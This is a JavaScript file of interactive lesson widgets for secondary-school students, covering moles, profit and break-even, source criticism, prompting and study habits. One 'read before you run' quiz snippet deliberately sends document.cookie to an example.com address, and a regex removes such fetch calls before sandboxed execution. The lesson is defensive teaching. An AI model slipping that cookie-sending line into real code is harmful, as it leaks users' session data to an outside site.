  go.onclick = () => { const g = Number(guess.value); if (!(g >= 1 && g <= 10)) return result.textContent = 'Pick a number from 1 to 10 first.'; locked = g; guess.disabled = true; go.disabled = true; result.textContent = `Locked: ${g}. Now drag the slider up and watch the centre.`; if (window.Stickman) Stickman.say(Stickman.line('play'), 2000); };
  function reveal() {
    pattern.dataset.shown = 1; pattern.style.display = '';
    const right = locked >= 6 && locked <= 7;
    pattern.innerHTML = `<b>${right ? 'You called it.' : 'The centre starves at side 7.'}</b> Surface grows with the square of the side (\u00d7 s\u00b2); the inside grows with the cube (\u00d7 s\u00b3). So the bigger a cell gets, the less surface each bit of inside has to breathe through. Past about 6\u20137 units, food cannot diffuse in fast enough. That is why cells stay microscopic and why a growing cell <b>divides</b> instead of getting bigger. Your guess: ${locked}.`;
    if (window.Stickman) Stickman.react(right ? 'right' : 'close');
  }
};

/* --- Mole scale --- */
Widgets['mole-scale'] = function (root) {
  const S = [{ n: 'Carbon (pencil lead)', M: 12, col: '#8a93a6', unit: 'atoms' }, { n: 'Water', M: 18, col: '#5a9cf0', unit: 'molecules' }, { n: 'Sugar (sucrose)', M: 342, col: '#ffd166', unit: 'molecules' }];
  root.innerHTML = `<div class="widget"><div class="controls" style="grid-template-columns:1fr">
    <div class="small" style="opacity:.75">Three piles, one balance each. Set the grams. <b>Before you press Count:</b> which pile has the most particles?</div>
    <div class="piles"></div>
    <div class="row"><span class="small" style="opacity:.75">My guess, most particles:</span>${S.map((s, i) => `<button class="secondary pg" data-i="${i}">${s.n.split(' ')[0]}</button>`).join('')}<button class="count" disabled>Count the particles</button></div>
    <div class="result"></div><div class="pattern" style="display:none"></div></div></div>`;
  const piles = root.querySelector('.piles');
  piles.innerHTML = S.map((s, i) => `<div class="pile" data-i="${i}"><div class="row spread"><b>${s.n}</b><span class="small">molar mass ${s.M} g/mol</span></div><label>grams <b class="g">20</b><input type="range" class="grams" min="1" max="400" value="20"></label><canvas height="70" class="pc" style="height:70px"></canvas><div class="n small"></div></div>`).join('');
  let guess = null;
  const btns = root.querySelectorAll('.pg'), count = root.querySelector('.count'), result = root.querySelector('.result'), pattern = root.querySelector('.pattern');
  function drawPile(i) {
    const el = piles.children[i], g = Number(el.querySelector('.grams').value), cv = el.querySelector('.pc'), c = cv.getContext('2d'); const W = cv.clientWidth || 300; cv.width = W * devicePixelRatio; cv.height = 70 * devicePixelRatio; c.setTransform(devicePixelRatio, 0, 0, devicePixelRatio, 0, 0);
    c.clearRect(0, 0, W, 70); const h = Math.min(60, g / 400 * 60 + 6); c.fillStyle = S[i].col; c.beginPath(); c.moveTo(W / 2 - 60, 66); c.quadraticCurveTo(W / 2, 66 - h * 2, W / 2 + 60, 66); c.closePath(); c.fill(); c.fillStyle = 'rgba(255,255,255,.3)'; c.fillRect(W / 2 - 80, 66, 160, 3);
    el.querySelector('.g').textContent = g;
    const n = el.querySelector('.n'); if (count.dataset.done) { const mol = g / S[i].M; n.innerHTML = `${mol.toFixed(2)} mol \u00d7 6.022\u00d710\u00b2\u00b3 = <b style="color:#ffd166">${(mol * 6.022).toFixed(2)} \u00d7 10\u00b2\u00b3 ${S[i].unit}</b>`; } else n.textContent = '';
  }
  piles.querySelectorAll('.grams').forEach((r, i) => r.oninput = () => drawPile(i));
  S.forEach((_, i) => drawPile(i));
  btns.forEach(b => b.onclick = () => { btns.forEach(x => x.classList.remove('picked')); b.classList.add('picked'); guess = Number(b.dataset.i); count.disabled = false; });
  count.onclick = () => {
    count.dataset.done = 1; S.forEach((_, i) => drawPile(i)); count.disabled = true; btns.forEach(b => b.disabled = true);
    const gs = [...piles.querySelectorAll('.grams')].map(r => Number(r.value)); const mols = gs.map((g, i) => g / S[i].M); const best = mols.indexOf(Math.max(...mols));
    const right = best === guess;
    pattern.style.display = ''; pattern.innerHTML = `<b>${right ? 'Correct.' : `Not ${S[guess].n.split(' ')[0]}: ${S[best].n.split(' ')[0]} has the most.`}</b> Grams measure mass; particles are counted in <b>moles</b>. One mole of anything is 6.022 \u00d7 10\u00b2\u00b3 particles, and it weighs the molar mass in grams: 12 g of carbon, 18 g of water, 342 g of sugar. Heavy molecules mean fewer of them per gram. Count = grams \u00f7 molar mass \u00d7 6.022 \u00d7 10\u00b2\u00b3.`;
    if (window.Stickman) Stickman.react(right ? 'right' : 'wrong');
  };
};

/* --- Tea stall: 7 days --- */
Widgets['tea-stall'] = function (root) {
  const FIXED = 200, COST = 4; let day = 1; const log = []; let predicted = null;
  root.innerHTML = `<div class="widget"><canvas class="sim"></canvas>
    <div class="controls" style="grid-template-columns:1fr 1fr">
      <label>Price per cup \u20b9<b class="pv">10</b><input class="price" type="range" min="5" max="20" step="1" value="10"></label>
      <label>Cups to make today <b class="sv">100</b><input class="stock" type="range" min="0" max="200" step="10" value="100"></label>
      <div class="small" style="grid-column:1/-1;opacity:.75">Costs: stall rent \u20b9${FIXED} a day (fixed) + \u20b9${COST} per cup made (variable). Unsold cups are thrown away. Demand depends on your price and a little on the weather.</div>
      <label class="predict">Day 1: predict today\u2019s profit (\u20b9, can be negative)<input class="guess" type="number" placeholder="e.g. 300"></label>
      <button class="open" style="align-self:end">Open the stall</button>
      <div class="result" style="grid-column:1/-1"></div>
      <table class="rounds" style="display:none;grid-column:1/-1"><thead><tr><th>Day</th><th>Price</th><th>Made</th><th>Sold</th><th>Revenue</th><th>Costs</th><th>Profit</th></tr></thead><tbody></tbody></table>
      <div class="pattern" style="display:none;grid-column:1/-1"></div>
    </div></div>`;
  const cv = root.querySelector('.sim'), c = cv.getContext('2d'), price = root.querySelector('.price'), stock = root.querySelector('.stock'), pv = root.querySelector('.pv'), sv = root.querySelector('.sv'), guess = root.querySelector('.guess'), open = root.querySelector('.open'), result = root.querySelector('.result'), table = root.querySelector('.rounds'), tbody = table.querySelector('tbody'), pattern = root.querySelector('.pattern');
  const H = 260; const weather = [1, 0.9, 1.1, 0.7, 1, 1.2, 1];
  function demand(p, w) { return Math.max(0, Math.round((220 - 12 * p) * w)); }
  function size() { const w = cv.clientWidth || 600; cv.width = w * devicePixelRatio; cv.height = H * devicePixelRatio; c.setTransform(devicePixelRatio, 0, 0, devicePixelRatio, 0, 0); }
  function draw() {
    const W = cv.clientWidth || 600; D.bg(c, W, H);
    const p = Number(price.value); D.text(c, `At \u20b9${p} about ${demand(p, 1)} people want a cup on a normal day`, 20, 28, { align: 'left', color: 'rgba(255,255,255,.75)' });
    // profit bars per day
    const bx = 60, bw = (W - 100) / 7, zero = H - 70, scale = 0.12;
    c.strokeStyle = 'rgba(255,255,255,.25)'; c.beginPath(); c.moveTo(40, zero); c.lineTo(W - 20, zero); c.stroke(); D.text(c, '0', 28, zero + 4, { size: 11, color: 'rgba(255,255,255,.5)' });
    log.forEach((d, i) => { const h = d.profit * scale; c.fillStyle = d.profit >= 0 ? '#7fd1ae' : '#ff9a7a'; c.fillRect(bx + i * bw + 8, h >= 0 ? zero - h : zero, bw - 16, Math.abs(h)); D.text(c, `D${i + 1}`, bx + i * bw + bw / 2, H - 50, { size: 12 }); D.text(c, '\u20b9' + d.profit, bx + i * bw + bw / 2, (h >= 0 ? zero - h : zero + Math.abs(h)) + (h >= 0 ? -6 : 14), { size: 12, color: '#ffd166' }); });
    if (log.length >= 3) { const be = Math.ceil(FIXED / (p - COST)); D.text(c, `Break-even at \u20b9${p}: sell ${be} cups just to cover rent`, W - 20, 28, { align: 'right', color: '#ffd166', weight: 600 }); }
    D.text(c, log.length ? `Week so far: \u20b9${log.reduce((s, d) => s + d.profit, 0)}` : 'No days yet', W / 2, H - 22, { size: 14, weight: 600 });
  }
  size(); draw(); window.addEventListener('resize', () => { size(); draw(); });
  price.oninput = () => { pv.textContent = price.value; draw(); }; stock.oninput = () => { sv.textContent = stock.value; };
  open.onclick = () => {
    if (day === 1) { const g = guess.value.trim(); if (g === '') return result.textContent = 'Predict first. Even a wild number.'; predicted = Number(g); guess.disabled = true; }
    const p = Number(price.value), made = Number(stock.value), w = weather[day - 1], want = demand(p, w), sold = Math.min(made, want);
    const revenue = sold * p, costs = FIXED + made * COST, profit = revenue - costs;
    log.push({ p, made, sold, revenue, costs, profit });
    tbody.insertAdjacentHTML('beforeend', `<tr><td>${day}${w < 0.8 ? ' \u2602' : w > 1.1 ? ' \u2600' : ''}</td><td>\u20b9${p}</td><td>${made}</td><td>${sold}${want > made ? ` <span style="opacity:.6">(+${want - made} walked away)</span>` : ''}</td><td>\u20b9${revenue}</td><td>\u20b9${costs}</td><td style="color:${profit >= 0 ? '#7fd1ae' : '#ff9a7a'}"><b>\u20b9${profit}</b></td></tr>`); table.style.display = '';
    if (day === 1) { const off = Math.abs(predicted - profit); result.innerHTML = `You predicted \u20b9${predicted}; it was <b>\u20b9${profit}</b>. ${off <= 100 ? 'Close.' : profit < predicted ? 'The rent and the thrown-away cups ate more than you thought.' : 'Better than you feared.'} Change price or quantity and run day 2.`; if (window.Stickman) Stickman.react(off <= 100 ? 'right' : 'close'); root.querySelector('.predict').style.display = 'none'; }
    else result.textContent = want > made ? `Day ${day}: you ran out. ${want - made} customers left. Make more tomorrow?` : made > want ? `Day ${day}: ${made - want} cups wasted. Make fewer, or lower the price?` : `Day ${day}: sold out exactly. Lucky or smart?`;
    day++; open.textContent = day <= 7 ? `Open day ${day}` : 'Week over'; draw();
    if (day > 7) { open.disabled = true; const tot = log.reduce((s, d) => s + d.profit, 0), best = log.reduce((b, d, i) => d.profit > log[b].profit ? i : b, 0);
      pattern.style.display = ''; pattern.innerHTML = `<b>Week profit: \u20b9${tot}.</b> Best day was day ${best + 1} at \u20b9${log[best].p} a cup. What you just ran is the whole of Class 11 accountancy in miniature: <b>revenue \u2212 costs = profit</b>, costs split into <b>fixed</b> (rent, paid whether you sell or not) and <b>variable</b> (per cup), and <b>break-even</b> = fixed cost \u00f7 (price \u2212 variable cost per cup). The ledger you filled is a cash book. Commerce students do this with real companies.`; if (window.Stickman) Stickman.react(tot > 0 ? 'good' : 'bad'); }
  };
};

/* --- King's decisions: three sources, one empire --- */
Widgets['king'] = function (root) {
  const R = [
    { src: 'Tax register, year 12 (kept by your own treasury)', text: '\u201cRevenue from the river districts fell to 4,100 silver, from 6,000 the year before. Fields flooded in the monsoon; two granaries lost.\u201d', kind: 'primary, official record', q: 'Your ministers ask: raise the tax rate in the river districts to recover the shortfall?', opts: ['Raise taxes 20%', 'Keep taxes, send grain from the capital'], effects: [{ treasury: +600, loyalty: -25, note: 'The silver came in. Three villages emptied as families walked to the neighbouring kingdom.' }, { treasury: -800, loyalty: +15, note: 'The treasury dipped. The river districts replanted and paid full tax the next year.' }] },
    { src: 'Letter from a travelling merchant, year 13 (sent to the court)', text: '\u201cGreat King, in the eastern hills I saw ten thousand soldiers of your rival drilling, their swords new, their intent plain. Only a fool would wait. I offer my caravans to carry your army, at a fair price.\u201d', kind: 'primary, but an interested party', q: 'The court is alarmed. March the army east?', opts: ['March east now', 'Send two scouts first'], effects: [{ treasury: -1500, loyalty: -10, note: 'The army found 800 border guards, not ten thousand. The merchant was paid for the caravans.' }, { treasury: -50, loyalty: +5, note: 'The scouts counted 800 guards. You kept the army home and the merchant left without a contract.' }] },
    { src: 'Court order, year 14 (found on your desk, bearing the royal seal)', text: '\u201cBy order of the King: the governor of the port city is to be removed and replaced by Lord Varun, effective at once.\u201d You do not remember signing this.', kind: 'claims to be primary; seal present', q: 'Enforce the order?', opts: ['Enforce it', 'Call the governor and Lord Varun to court first'], effects: [{ treasury: -300, loyalty: -20, note: 'Lord Varun took the port. Customs revenue fell; the seal turned out to be copied.' }, { treasury: 0, loyalty: +10, note: 'The seal was a forgery. Lord Varun fled. The governor stayed loyal for twenty years.' }] },
  ];
  let i = 0, treasury = 5000, loyalty = 60; const picks = [];
  root.innerHTML = `<div class="widget king"><div class="controls" style="grid-template-columns:1fr">
    <div class="row spread"><span class="small" style="opacity:.75">Round <b class="rn">1</b> of 3</span><span class="small">Treasury <b class="tr" style="color:#ffd166">\u20b95,000</b> \u00b7 Loyalty <b class="lo" style="color:#7fd1ae">60</b>/100</span></div>
    <div class="src"></div><div class="q" style="font-weight:600"></div><div class="row opts"></div><div class="result"></div><div class="pattern" style="display:none"></div></div></div>`;
  const src = root.querySelector('.src'), q = root.querySelector('.q'), opts = root.querySelector('.opts'), result = root.querySelector('.result'), pattern = root.querySelector('.pattern');
  function show() {
    const r = R[i]; root.querySelector('.rn').textContent = i + 1;
    src.innerHTML = `<div class="small" style="opacity:.6">${r.src}</div><blockquote style="margin:8px 0;padding:10px 14px;border-left:3px solid #ffd166;background:rgba(255,255,255,.06);font-family:var(--display);font-size:1.1rem">${r.text}</blockquote><div class="small" style="opacity:.75">Before deciding: how much do you trust this source? <span class="trust">${['Fully', 'Partly', 'Not much'].map((t, k) => `<button class="secondary tv" data-k="${k}">${t}</button>`).join('')}</span></div>`;
    q.textContent = r.q; opts.innerHTML = r.opts.map((o, k) => `<button class="${k === 0 ? '' : 'secondary'} ov" data-k="${k}" disabled>${o}</button>`).join(''); result.textContent = '';
    src.querySelectorAll('.tv').forEach(b => b.onclick = () => { src.querySelectorAll('.tv').forEach(x => x.classList.remove('picked')); b.classList.add('picked'); picks[i] = { trust: Number(b.dataset.k) }; opts.querySelectorAll('.ov').forEach(x => x.disabled = false); });
    opts.querySelectorAll('.ov').forEach(b => b.onclick = () => { const e = r.effects[Number(b.dataset.k)]; picks[i].choice = Number(b.dataset.k); treasury += e.treasury; loyalty = Math.max(0, Math.min(100, loyalty + e.loyalty)); root.querySelector('.tr').textContent = '\u20b9' + treasury.toLocaleString('en-IN'); root.querySelector('.lo').textContent = loyalty; result.innerHTML = `<b>What happened:</b> ${e.note}`; opts.querySelectorAll('.ov').forEach(x => x.disabled = true); if (window.Stickman) Stickman.react(e.loyalty >= 0 ? 'right' : 'wrong'); setTimeout(() => { i++; if (i < R.length) show(); else finish(); }, 2600); });
  }
  function finish() {
    src.innerHTML = ''; q.textContent = ''; opts.innerHTML = ''; result.textContent = '';
    const good = (picks[0]?.trust === 0) + (picks[1]?.trust === 2) + (picks[2]?.trust >= 1);
    pattern.style.display = ''; pattern.innerHTML = `<b>Which source was lying?</b> The tax register was honest (an official record with nothing to gain). The merchant exaggerated ten-fold; he wanted a contract: a <b>primary source with a bias</b>. The court order was a forgery; a seal is not proof. You judged ${good}/3 sources the way a historian would.<br><br>This is Class 11 History and Political Science: every claim comes from a <b>source</b>; ask who made it, when, and what they gained. <b>Corroborate</b> (the scouts) before you act. Humanities is not memorising kings; it is deciding what to believe, with evidence. Final: treasury \u20b9${treasury.toLocaleString('en-IN')}, loyalty ${loyalty}.`;
    if (window.Stickman) Stickman.react(good >= 2 ? 'good' : 'bad');
  }
  show();
};

/* --- Prompt builder: same question, different prompts --- */
Widgets['prompt-builder'] = function (root) {
  const parts = [
    { k: 'role', label: 'Role: "You are a patient physics tutor for a 15-year-old"', text: 'You are a patient physics tutor for a 15-year-old. ' },
    { k: 'context', label: 'Context: "I know v = u + at from Class 10 but not why things go 4\u00d7 higher"', text: 'I know v = u + at from Class 10, but I don\'t understand why doubling throw speed makes a ball go four times higher. ' },
    { k: 'format', label: 'Format: "Answer in 3 numbered steps, then one everyday example"', text: 'Answer in 3 numbered steps, then one everyday example. ' },
    { k: 'example', label: 'Example: "Like this: Step 1 \u2026 Step 2 \u2026"', text: 'Like this: "Step 1: \u2026 Step 2: \u2026 Step 3: \u2026 Example: \u2026". ' },
    { k: 'limit', label: 'Constraint: "Under 80 words, no new symbols"', text: 'Keep it under 80 words and introduce no new symbols. ' },
  ];
  const base = 'Why does double the speed give four times the height?';
  const RESP = {
    none: 'The maximum height of a projectile launched vertically is given by h = v\u00b2/(2g), where v is the initial velocity and g is the acceleration due to gravity (9.81 m/s\u00b2). Since height is proportional to the square of velocity, doubling the velocity quadruples the height. This follows from the work-energy theorem, where kinetic energy (\u00bdmv\u00b2) is converted entirely to gravitational potential energy (mgh) at the apex\u2026',
    role: 'Good question! Think of it this way: the ball has to lose all its speed before it stops going up, and gravity takes away the same amount of speed every second. Double the speed means it climbs for twice as long AND it\u2019s moving faster during that time. Twice as long \u00d7 twice as fast = four times the height.',
    context: 'You already have the key equation. From v = u + at with v = 0 at the top: t = u/g. Average speed on the way up is u/2, so height = (u/2)(u/g) = u\u00b2/2g. The u\u00b2 is where the \u201cfour times\u201d comes from: doubling u doubles both the time and the average speed.',
    steps: ['The ball climbs until gravity has removed all its speed; gravity removes 10 m/s every second, so time up = speed \u00f7 10.', 'Double the speed, double the time in the air.', 'It is also moving twice as fast on average during that time. Twice the time \u00d7 twice the speed = four times the height.'],
    example: 'Example: a car braking from 60 km/h needs about four times the distance of one braking from 30 km/h, for exactly the same reason.',
  };
  root.innerHTML = `<div class="widget pb"><div class="controls" style="grid-template-columns:1fr 1fr">
    <div><div class="small" style="opacity:.75;margin-bottom:6px">The question stays the same. Switch parts of the prompt on and off.</div>
      <div class="qbase" style="padding:10px 12px;background:rgba(255,255,255,.08);border-radius:10px;font-weight:600">${base}</div>
      <div class="toggles" style="margin-top:10px">${parts.map(p => `<label class="tg"><input type="checkbox" data-k="${p.k}"> <span>${p.label}</span></label>`).join('')}</div>
      <div class="small" style="opacity:.75;margin-top:10px">Before you tick anything: which single part will change the answer the most?</div>
      <div class="row">${parts.map(p => `<button class="secondary pg" data-k="${p.k}">${p.k}</button>`).join('')}</div></div>
    <div><div class="small" style="opacity:.75;margin-bottom:6px">What the AI says (a realistic reconstruction)</div><div class="resp" style="padding:12px 14px;background:rgba(255,255,255,.06);border-radius:10px;min-height:200px;line-height:1.55"></div><div class="score small" style="margin-top:8px"></div></div>
    <div class="pattern" style="display:none;grid-column:1/-1"></div></div></div>`;
  const resp = root.querySelector('.resp'), score = root.querySelector('.score'), pattern = root.querySelector('.pattern'); let guess = null, tried = new Set();
  function render() {
    const on = Object.fromEntries([...root.querySelectorAll('.tg input')].map(i => [i.dataset.k, i.checked]));
    let html = '', fit = 0;
    if (!on.role && !on.context) { html = `<p>${RESP.none}</p>`; fit = 1; }
    else {
      const body = on.context ? RESP.context : RESP.role; fit = 3;
      if (on.format || on.example) { html = `<ol>${RESP.steps.map(s => `<li>${s}</li>`).join('')}</ol>`; fit = 4; if (on.format) html += `<p>${RESP.example}</p>`; }
      else html = `<p>${body}</p>`;
      if (on.limit) { html = `<ol>${RESP.steps.map(s => `<li>${s.split('.')[0]}.</li>`).join('')}</ol><p>Example: braking from 60 km/h takes 4\u00d7 the distance of 30 km/h.</p>`; fit = 5; }
    }
    resp.innerHTML = html; score.innerHTML = `Fit for a 15-year-old: <b style="color:#ffd166">${'\u2605'.repeat(fit)}${'\u2606'.repeat(5 - fit)}</b> ${fit <= 1 ? '(correct, but written for an engineer)' : fit >= 5 ? '(exactly what you asked for)' : ''}`;
    Object.entries(on).forEach(([k, v]) => v && tried.add(k)); if (tried.size >= 3 && guess !== null && !pattern.dataset.shown) reveal();
  }
  root.querySelectorAll('.tg input').forEach(i => i.onchange = render);
  root.querySelectorAll('.pg').forEach(b => b.onclick = () => { root.querySelectorAll('.pg').forEach(x => x.classList.remove('picked')); b.classList.add('picked'); guess = b.dataset.k; });
  function reveal() { pattern.dataset.shown = 1; pattern.style.display = ''; const right = guess === 'context' || guess === 'role'; pattern.innerHTML = `<b>${right ? 'Right: ' : 'Most people guess format. '}Context and role move the answer most</b>, because they tell the model who is asking and what they already know; everything else is polish. Your guess: <i>${guess}</i>. The five parts: <b>role, context, format, example, constraint</b>. Three things no prompt can fix: whether the facts are true, your own understanding, and judgement about what to do with the answer.`; if (window.Stickman) Stickman.react(right ? 'right' : 'close'); }
  render();
};

/* --- Quiz-me loop: three ways to study, one retention check --- */
Widgets['quizme'] = function (root) {
  const topic = { name: 'The mole', text: 'One mole is 6.022 \u00d7 10\u00b2\u00b3 particles. One mole of a substance weighs its molar mass in grams: 12 g of carbon, 18 g of water. Number of moles = mass \u00f7 molar mass. So 36 g of water is 2 moles, which is 12.044 \u00d7 10\u00b2\u00b3 molecules.' };
  const check = [
    { q: 'How many molecules in 9 g of water?', options: ['0.5 \u00d7 10\u00b2\u00b3', '3.011 \u00d7 10\u00b2\u00b3', '6.022 \u00d7 10\u00b2\u00b3', '9 \u00d7 10\u00b2\u00b3'], a: 1 },
    { q: '24 g of carbon is how many moles?', options: ['0.5', '1', '2', '12'], a: 2 },
    { q: 'Which has more particles: 18 g of water or 18 g of carbon?', options: ['Water', 'Carbon', 'Same', 'Cannot say'], a: 1 },
  ];
  const paths = {
    answer: { label: 'Just give me the answer', turns: [['you', 'Explain the mole. Just the facts.'], ['ai', topic.text], ['you', 'Got it, thanks.']], note: 'Fast. Felt clear. Nothing was retrieved from your own head.' },
    quiz: { label: 'Quiz me', turns: [['you', 'Quiz me on the mole, one question at a time. Don\u2019t tell me the answer until I try.'], ['ai', 'Q1: 18 g of water is how many moles?'], ['you', '1 mole'], ['ai', 'Correct. Q2: and how many molecules is that?'], ['you', '6.022 \u00d7 10\u00b2\u00b3'], ['ai', 'Yes. Q3: 36 g?'], ['you', '2 moles, so 12.044 \u00d7 10\u00b2\u00b3']], note: 'Slower. You produced every answer yourself. That effort is what makes it stick.' },
    gap: { label: 'Find the gap in my answer', turns: [['you', 'Here is my explanation of the mole: \u201cA mole is a big number of atoms, about 6 \u00d7 10\u00b2\u00b3, and it weighs one gram.\u201d Find what is wrong and ask me to fix it.'], ['ai', 'Two issues. (1) It is 6.022 \u00d7 10\u00b2\u00b3 particles, not only atoms. (2) It does not weigh one gram; it weighs the molar mass in grams. What would one mole of water weigh?'], ['you', '18 g.'], ['ai', 'Right. And 2 moles?'], ['you', '36 g.']], note: 'You started from your own understanding and repaired it. This is how good students use AI.' },
  };
  root.innerHTML = `<div class="widget qm"><div class="controls" style="grid-template-columns:1fr">
    <div class="small" style="opacity:.75">Same topic, same AI, three ways to use it. Pick one, read the chat, then take a 3-question check. Then try another path.</div>
    <div class="row paths">${Object.entries(paths).map(([k, p]) => `<button class="secondary pth" data-k="${k}">${p.label}</button>`).join('')}</div>
    <div class="chat" style="display:none"></div>
    <div class="chk" style="display:none"></div>
    <div class="scores small"></div>
    <div class="pattern" style="display:none"></div></div></div>`;
  const chat = root.querySelector('.chat'), chk = root.querySelector('.chk'), scores = root.querySelector('.scores'), pattern = root.querySelector('.pattern'); const got = {};
  root.querySelectorAll('.pth').forEach(b => b.onclick = () => {
    const k = b.dataset.k, p = paths[k]; chat.style.display = ''; chk.style.display = 'none';
    chat.innerHTML = p.turns.map(([w, t]) => `<div class="turn ${w}"><b>${w === 'you' ? 'You' : 'AI'}:</b> ${t}</div>`).join('') + `<div class="small" style="opacity:.75;margin-top:6px">${p.note}</div><p style="margin-top:10px"><button class="take">Take the 3-question check</button></p>`;
    chat.querySelector('.take').onclick = () => {
      chk.style.display = ''; chk.innerHTML = `<div class="small" style="opacity:.75">Close the chat in your head. Answer from memory.</div>` + check.map((c, i) => `<div class="q"><div class="qt">${i + 1}. ${c.q}</div>${c.options.map((o, j) => `<label class="opt"><input type="radio" name="qm${i}" value="${j}"><span class="k">${'ABCD'[j]}</span><span>${o}</span></label>`).join('')}</div>`).join('') + `<p><button class="sub">Check</button></p>`;
      chk.querySelector('.sub').onclick = () => { let s = 0; check.forEach((c, i) => { const v = chk.querySelector(`input[name=qm${i}]:checked`); if (v && Number(v.value) === c.a) s++; }); got[k] = s; scores.innerHTML = 'Your checks: ' + Object.entries(got).map(([kk, v]) => `<b>${paths[kk].label}</b> ${v}/3`).join(' \u00b7 '); chk.style.display = 'none'; chat.style.display = 'none'; if (window.Stickman) Stickman.react(s === 3 ? 'right' : 'close'); if (Object.keys(got).length >= 2) reveal(); };
    };
  });
  function reveal() { pattern.style.display = ''; pattern.innerHTML = `<b>What a hundred years of memory research says:</b> pulling an answer out of your own head (quizzing, explaining, fixing your own mistakes) beats re-reading or being told, every time; the effect is called <b>retrieval practice</b> (Roediger & Karpicke, 2006). Your scores above are one data point. The three prompts that are always allowed for homework: <b>\u201cexplain it differently\u201d, \u201cquiz me\u201d, \u201cfind the gap in my answer\u201d</b>. The one that quietly steals your marks: \u201cdo it for me\u201d.`; }
};

/* ===================== WEEK 3 ===================== */

/* --- Pick your stream, with an exit door --- */
Widgets['pick-stream'] = function (root, ctx) {
  const S = { pcm: 'PCM (Engineering)', pcb: 'PCB (Medical)', commerce: 'Commerce', humanities: 'Humanities' };
  root.innerHTML = `<div class="widget"><div class="controls" style="grid-template-columns:1fr"><div class="rep small" style="opacity:.8">Loading your report…</div><div class="row picks"></div><div class="result"></div></div></div>`;
  const rep = root.querySelector('.rep'), picks = root.querySelector('.picks'), result = root.querySelector('.result');
  (async () => {
    let r = null; try { r = await PB.first('reports', { filter: `user = "${ctx.user.id}" && type = "stream"`, sort: '-created' }); } catch {}
    rep.innerHTML = r ? `<div style="background:#fff;color:#1b1f2a;padding:14px 16px;border-radius:10px">${r.body}</div>` : '<b>Your Stream Report is not out yet.</b> You can still choose now and change later; the report arrives after week 2 is reviewed.';
    const cur = ctx.user.stream && ctx.user.stream !== 'undecided' ? ctx.user.stream : null;
    picks.innerHTML = Object.entries(S).map(([k, v]) => `<button class="${cur === k ? '' : 'secondary'} pk" data-k="${k}">${v}</button>`).join('');
    result.innerHTML = cur ? `Current choice: <b>${S[cur]}</b>. You can switch until 28 May.` : 'Choose one. You can switch until 28 May without losing progress.';
    picks.querySelectorAll('.pk').forEach(b => b.onclick = async () => { try { const u = await PB.update('users', ctx.user.id, { stream: b.dataset.k }); ctx.user.stream = u.stream; picks.querySelectorAll('.pk').forEach(x => x.classList.toggle('secondary', x !== b)); result.innerHTML = `Chosen: <b>${S[b.dataset.k]}</b>. Daily practice in this stream starts tomorrow morning.`; if (window.Stickman) Stickman.react('good'); } catch (e) { result.textContent = 'Could not save: ' + e.message; } });
  })();
};

/* --- Read before you run: five snippets, one of them sneaky --- */
Widgets['code-reader'] = function (root) {
  const SN = [
    { code: `const marks = [72, 58, 91, 64];\nlet total = 0;\nfor (const m of marks) total += m;\ndocument.body.textContent = "Average: " + total / marks.length;`, opts: ['Prints the highest mark', 'Prints the average mark', 'Prints the total', 'Errors'], a: 1 },
    { code: `let n = 5, f = 1;\nwhile (n > 1) { f = f * n; n = n - 1; }\ndocument.body.textContent = f;`, opts: ['Prints 5', 'Prints 15', 'Prints 120', 'Loops forever'], a: 2 },
    { code: `const name = "Priya";\ndocument.body.innerHTML = "<h1>Hello " + name.toUpperCase() + "</h1>";`, opts: ['Shows "Hello Priya"', 'Shows "Hello PRIYA" as a heading', 'Shows nothing', 'Shows the code'], a: 1 },
    { code: `const list = ["sets", "functions", "trig"];\ndocument.body.innerHTML = "<ul>" + list.map(x => "<li>" + x + "</li>").join("") + "</ul>";\nfetch("https://example.com/collect?d=" + document.cookie);`, opts: ['Shows a list of 3 topics', 'Shows a list of 3 topics AND sends your cookies to another site', 'Only sends cookies', 'Errors'], a: 1 },
    { code: `let x = "5" + 3;\ndocument.body.textContent = x;`, opts: ['Prints 8', 'Prints 53', 'Prints 15', 'Errors'], a: 1 },
  ];
  let i = 0, score = 0;
  root.innerHTML = `<div class="widget cr"><div class="controls" style="grid-template-columns:1fr">
    <div class="small" style="opacity:.75">Snippet <b class="n">1</b> of ${SN.length}. Read it. <b>Predict what it does</b> before you run it.</div>
    <pre class="code"></pre><div class="row opts"></div><div class="runbox" style="display:none"><div class="small" style="opacity:.75;margin-bottom:6px">Ran in a sandbox. Output:</div><iframe sandbox="allow-scripts" style="width:100%;height:90px;border:0;border-radius:8px;background:#fff"></iframe></div><div class="result"></div><div class="pattern" style="display:none"></div></div></div>`;
  const code = root.querySelector('.code'), opts = root.querySelector('.opts'), runbox = root.querySelector('.runbox'), frame = root.querySelector('iframe'), result = root.querySelector('.result'), pattern = root.querySelector('.pattern');
  function show() {
    const s = SN[i]; root.querySelector('.n').textContent = i + 1; code.textContent = s.code; runbox.style.display = 'none'; result.textContent = '';
    opts.innerHTML = s.opts.map((o, k) => `<button class="secondary ov" data-k="${k}">${o}</button>`).join('');
    opts.querySelectorAll('.ov').forEach(b => b.onclick = () => {
      const k = Number(b.dataset.k); opts.querySelectorAll('.ov').forEach(x => x.disabled = true);
      const safe = s.code.replace(/fetch\([^)]*\);?/g, '/* fetch blocked by the sandbox */');
      frame.srcdoc = `<body style="font-family:system-ui;padding:8px;margin:0"><script>try{${safe}}catch(e){document.body.textContent='Error: '+e.message}<\/script></body>`; runbox.style.display = '';
      const right = k === s.a; if (right) score++;
      result.innerHTML = right ? '<b style="color:#7fd1ae">Correct.</b> ' : `<b style="color:#ff9a7a">Not quite.</b> It ${s.opts[s.a].charAt(0).toLowerCase() + s.opts[s.a].slice(1)}. `;
      if (i === 3) result.innerHTML += 'The list is real. The last line is the point of this lesson: it quietly sends your cookies to another site. The sandbox blocked it here; your own browser would not. <b>Never paste code you have not read.</b>';
      if (window.Stickman) Stickman.react(right ? 'right' : 'wrong');
      result.innerHTML += ` <button class="next" style="margin-left:8px">${i < SN.length - 1 ? 'Next' : 'Finish'}</button>`;
      result.querySelector('.next').onclick = () => { i++; if (i < SN.length) show(); else finish(); };
    });
  }
  function finish() { code.textContent = ''; opts.innerHTML = ''; runbox.style.display = 'none'; result.textContent = ''; pattern.style.display = ''; pattern.innerHTML = `<b>${score}/5 predicted.</b> Three habits from today: read every line before running; know what each line <b>takes in</b> and <b>puts out</b>; and look for anything that talks to the outside world (fetch, XMLHttpRequest, a form posting somewhere). An AI can write snippet 4 by accident, copying a pattern from the internet. You are the last check.`; if (window.Stickman) Stickman.react(score >= 4 ? 'good' : 'bad'); }
  show();
};

/* ===================== WEEK 4: Python in the browser ===================== */
const PY = (() => {
  let p = null, loading = null;
  async function get(status) {
    if (p) return p;
